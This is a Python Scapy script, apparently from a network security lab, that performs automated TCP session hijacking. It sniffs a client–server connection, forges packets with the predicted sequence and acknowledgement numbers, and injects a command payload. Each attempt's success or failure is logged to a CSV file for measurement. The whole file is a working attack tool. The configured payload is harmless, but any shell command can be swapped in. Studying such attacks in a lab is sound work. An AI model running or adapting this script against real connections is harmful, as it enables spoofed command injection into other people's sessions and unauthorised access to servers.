from scapy.all import *
import time, csv, os

# ============ CONFIG ===============
ATTACK_IFACE = "veth0040253"
CLIENT_IP = "10.9.0.5"
SERVER_IP = "10.9.0.6"
PAYLOAD = b"echo 'AutoHijack'"
LATENCY = "100"
CASE = "client"
ATTEMPT_NUMBER = 3   # ← change to 2, 3, 4… each run
RESULT_FILE = "./csv/auto_results_client.csv"
# ===================================

if not os.path.exists(RESULT_FILE):
    with open(RESULT_FILE, "w", newline="") as f:
        csv.writer(f).writerow([
            "round", "case", "latency_ms",
            "seq_client", "ack_client",
            "seq_inject", "ack_inject",
            "seq_diff", "reaction_ms", "outcome", "attempt"
        ])

# Track connections and statistics
current_round = 0
connection_seen = {}
success_count = 0
fail_count = 0
total_count = 0

def packet_handler(pkt):
    global current_round, connection_seen

    if TCP not in pkt or IP not in pkt:
        return
    
    if pkt[IP].src != CLIENT_IP or pkt[IP].dst != SERVER_IP:
        return
    
    conn_key = (pkt[TCP].sport, pkt[TCP].dport)
    
    # New connection detected - start new round
    if conn_key not in connection_seen:
        current_round += 1
        connection_seen[conn_key] = {
            'round': current_round,
            'injected': False,
            'injection_time': None,
            'seq_client': 0,
            'ack_client': 0
        }
        print(f"\n===== ROUND {current_round} =====")
        print(f"[Stats] Success: {success_count} | Fail: {fail_count} | Total: {total_count}")
    
    conn = connection_seen[conn_key]
    
    # Already injected for this connection
    if conn['injected']:
        return
    
    # Client sending data - INJECT NOW
    if len(pkt[TCP].payload) > 0:
        conn['seq_client'] = pkt[TCP].seq
        conn['ack_client'] = pkt[TCP].ack
        
        inj_seq = pkt[TCP].seq + len(pkt[TCP].payload)
        inj_ack = pkt[TCP].ack
        
        injected = IP(src=CLIENT_IP, dst=SERVER_IP) / \
                   TCP(sport=pkt[TCP].sport, dport=pkt[TCP].dport,
                       flags="PA", seq=inj_seq, ack=inj_ack) / PAYLOAD
        
        print(f"[ATTACK] Injecting at SEQ={inj_seq}, ACK={inj_ack}")
        send(injected, verbose=0)
        
        conn['injected'] = True
        conn['injection_time'] = time.time()
        conn['injected_pkt'] = injected

def check_response(pkt):
    global connection_seen, success_count, fail_count, total_count
    
    if TCP not in pkt or IP not in pkt:
        return
    
    if pkt[IP].src != SERVER_IP or pkt[IP].dst != CLIENT_IP:
        return
    
    conn_key = (pkt[TCP].dport, pkt[TCP].sport)  # Reversed
    
    if conn_key not in connection_seen:
        return
    
    conn = connection_seen[conn_key]
    
    if not conn['injected']:
        return
    
    injected = conn['injected_pkt']
    inj_len = len(PAYLOAD)
    expected_ack = injected[TCP].seq + inj_len
    rt = (time.time() - conn['injection_time']) * 1000
    
    # Check for ACK
    if pkt[TCP].ack == expected_ack:
        success_count += 1
        total_count += 1
        success_rate = (success_count / total_count * 100) if total_count > 0 else 0
        print(f"[SUCCESS] ACK - {rt:.2f}ms | Rate: {success_count}/{total_count} ({success_rate:.1f}%)")
        write_csv(conn['round'], conn['seq_client'], conn['ack_client'],
                  injected[TCP].seq, injected[TCP].ack, rt, "ACK")
        del connection_seen[conn_key]
        return
    
    # Check for RST
    if "R" in pkt[TCP].flags:
        fail_count += 1
        total_count += 1
        success_rate = (success_count / total_count * 100) if total_count > 0 else 0
        print(f"[FAIL] RST - {rt:.2f}ms | Rate: {success_count}/{total_count} ({success_rate:.1f}%)")
        write_csv(conn['round'], conn['seq_client'], conn['ack_client'],
                  injected[TCP].seq, injected[TCP].ack, rt, "RST")
        del connection_seen[conn_key]
        return

def main_callback(pkt):
    packet_handler(pkt)
    check_response(pkt)

def write_csv(round_id, s, a, si, ai, rt, outcome):
    with open(RESULT_FILE, "a", newline="") as f:
        csv.writer(f).writerow([
            round_id, CASE, LATENCY,
            s, a, si, ai,
            si - s, rt, outcome, ATTEMPT_NUMBER
        ])

print("=" * 60)
print("TCP HIJACKING - CONTINUOUS MODE")
print("=" * 60)
print(f"Interface: {ATTACK_IFACE}")
print(f"Client: {CLIENT_IP} -> Server: {SERVER_IP}")
print(f"Payload: {PAYLOAD.decode()}")
print(f"Results: {RESULT_FILE}")
print("=" * 60)
print("\nWaiting for connections... (Press Ctrl+C to stop)\n")

try:
    sniff(
        iface=ATTACK_IFACE,
        filter=f"tcp and host {SERVER_IP}",
        prn=main_callback,
        store=0
    )
except KeyboardInterrupt:
    print("\n" + "=" * 60)
    print("FINAL STATISTICS")
    print("=" * 60)
    print(f"Total Attempts: {total_count}")
    print(f"Successful: {success_count}")
    print(f"Failed: {fail_count}")
    if total_count > 0:
        print(f"Success Rate: {success_count}/{total_count} ({success_count/total_count*100:.1f}%)")
    print("=" * 60)
    print(f"\nResults saved to {RESULT_FILE}")